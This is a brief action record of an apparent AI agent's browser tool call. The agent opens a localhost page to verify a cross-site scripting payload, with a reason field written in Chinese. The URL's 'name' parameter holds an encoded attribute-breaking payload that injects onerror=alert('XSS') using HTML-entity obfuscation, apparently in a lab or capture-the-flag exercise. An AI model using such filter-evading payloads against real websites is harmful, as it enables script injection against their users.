# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用真实浏览器打开实体 payload URL，验证 alert('XSS') 是否真正执行","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","timeout":25,"url":"http://127.0.0.1:33076/page?name=x%22%20onerror%3Dalert%26%2340%3B%26apos%3BXSS%26apos%3B%26%2341%3B%20x%3D%22"},"identifier":"browser_open_payload"}
```

